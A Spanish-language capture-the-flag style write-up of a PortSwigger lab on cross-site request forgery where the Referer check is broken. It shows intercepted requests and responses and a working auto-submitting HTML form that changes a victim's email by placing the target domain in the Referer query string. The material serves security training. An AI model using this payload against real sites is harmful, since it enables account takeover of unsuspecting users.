## Lab: 
Lab: CSRF with broken Referer validation´

# Objetivo y vulnerabilidad:
El objetivo de este laboratorio es encontrar la vulnerabilidad, que según nos dice la letra está en el cambio de email a través del refer.
Intenta detectar y bloquear solicitudes entre dominios, pero el mecanismo de detección puede eludirse.

# Herramientas:
-Burp Suite (Proxy y Repeater).
-Exploit server 

## Paso a paso
Primero que nada debemos entender el trá´fico, para esto utilizo el proxy burpsuite, pero la letra ya nos dice que debemos utilizar un html, por ende debemos encontrar donde está la vulnerabilidad del mismo.
1- Nos logueamos wiener:peter
2- Miramos en proxy, e interceptamos el cambio de correo.
3- Si cambiamos el referer por google.com, nos salta error 400 (Error.png)
HTTP/2 400 Bad Request
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 24
"Invalid referer header"

4-Entonces probamos lo siguiente:
Referer: https://google.com?0a9800c503c1399a8069030c008000fd.web-security-academy.net

5-HTTP/2 302 Found
Location: /my-account?id=wiener
X-Frame-Options: SAMEORIGIN
Content-Length: 0

Por ende, podemos poner esto en el body del exploit server:

<html>
<body>

<form action="https://0a9800c503c1399a8069030c008000fd.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="cambio123@gmail.com">
</form>

<script>
history.pushState("", "", "/?0a9800c503c1399a8069030c008000fd.web-security-academy.net");
document.forms[0].submit();
</script>

</body>
</html>

Con el refeerrer: Referrer-Policy: unsafe-url

## Resultado
Evidencia.png


